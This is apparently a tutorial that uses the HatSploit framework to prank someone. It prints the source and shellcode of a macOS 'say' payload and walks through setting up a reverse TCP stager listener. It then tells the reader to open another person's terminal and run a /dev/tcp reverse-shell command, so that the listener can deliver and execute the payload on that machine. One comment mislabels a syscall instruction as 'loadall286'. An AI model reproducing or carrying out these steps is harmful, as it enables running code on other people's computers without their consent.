So, yeah, HatSploit is not for trolling, but for learning something new from the vulnerabilities world. Sometimes we want to enjoy something, and why not at this time?

## How it Started

HatSploit Framework has a payload named `macos/x64/say`, you can see it below.

```python
#!/usr/bin/env python3

#
# This payload requires HatSploit: https://hatsploit.netlify.app
# Current source: https://github.com/EntySec/HatSploit
#

import struct

from hatvenom import HatVenom
from hatsploit.lib.payload import Payload


class HatSploitPayload(Payload, HatVenom):
    details = {
        'Category': "stager",
        'Name': "macOS x64 Say",
        'Payload': "macos/x64/say",
        'Authors': [
            'Ivan Nikolsky (enty8080)'
        ],
        'Description': "Say payload for macOS x64.",
        'Comments': [
            ''
        ],
        'Architecture': "x64",
        'Platform': "macos",
        'Risk': "low",
        'Type': "one_side"
    }

    options = {
        'MESSAGE': {
            'Description': "Message to say.",
            'Value': "Hello, Friend!",
            'Type': None,
            'Required': True
        }
    }

    def run(self):
        message = self.parse_options(self.options)

        offsets = {
            'message': (message + '\x00').encode(),
            'call': b'\xe8' + struct.pack("<I", len((message + '\x00').encode()) + 0xd)
        }

        self.output_process("Generating shellcode...")
        shellcode = (
            b"\x48\x31\xC0"          # xor rax,rax
            b"\xB8\x3B\x00\x00\x02"  # mov eax,0x200003b
            b":call:"
            b"/usr/bin/say\x00"
            b":message:"
            b"\x48\x8B\x3C\x24"      # mov rdi,[rsp]
            b"\x4C\x8D\x57\x0D"      # lea r10,[rdi+0xd]
            b"\x48\x31\xD2"          # xor rdx,rdx
            b"\x52"                  # push rdx
            b"\x41\x52"              # push r10
            b"\x57"                  # push rdi
            b"\x48\x89\xE6"          # mov rsi,rsp
            b"\x0F\x05"              # loadall286
        )

        self.output_process("Generating payload...")
        payload = self.generate('macho', 'x64', shellcode, offsets)

        return payload
```

This payload provides a macOS x64 Mach-O executable that just says something (funny I think). You can see its assembly code below.

```assembly
xor rax,rax
mov eax,0x200003b ; syscall
mov rdi,[rsp]
lea r10,[rdi+0xd]
xor rdx,rdx
push rdx
push r10
push rdi
mov rsi,rsp
loadall286
```

So why not use this for trolling?

## Setting Up

First, we need to configure HatSploit to handle tcp connections, for this, we will use `exploit/unix/stager/reverse_tcp`.

```
(hsf)> use exploit/unix/stager/reverse_tcp
[*] Using default payload unix/generic/bash_reverse_tcp...
(hsf: exploit: Reverse TCP Stager)> set payload macos/x64/say
[i] PAYLOAD ==> macos/x64/say
(hsf: exploit: Reverse TCP Stager)> show options
 
Module Options (exploit/unix/stager/reverse_tcp):
 
    Option     Value            Required    Description                 
    ------     -----            --------    -----------                 
    FOREVER    no               no          Start listener forever.     
    PAYLOAD    macos/x64/say    yes         Payload to use.             
    SRVHOST    0.0.0.0          yes         Local host to listen on.    
    SRVPORT    8888             yes         Local port to listen on.    
 
 
Payload Options (macos/x64/say):
 
    Option     Value             Required    Description        
    ------     -----             --------    -----------        
    MESSAGE    Hello, Friend!    yes         Message to say.    
 
(hsf: exploit: Reverse TCP Stager)>
```

Payload configured to say `Hello, Friend!`, so let's change it to something more fun.

```
(hsf: exploit: Reverse TCP Stager)> set message 'Look behind yourself'
[i] MESSAGE ==> Look behind yourself
(hsf: exploit: Reverse TCP Stager)>
```

Pretty funny, isn't it? Now, let's start our module in the background `run -j`.

```
(hsf: exploit: Reverse TCP Stager)> run -j
[*] Configuring macos/x64/say payload...
[*] Generating shellcode...
[*] Generating payload...
[*] Running module as a background job...
[i] Module started as a background job 0.
[*] Listening on port 8888...
```

Now open someones terminal and type something like this - `/bin/sh &>/dev/tcp/<ip>/8888 0>&1` to send tcp request.

```
[*] Connecting to 192.168.2.110...   
[*] Establishing connection...       
[*] Sending payload stage...         
[!] Payload completed but no session was created.
[*] Executing payload...
```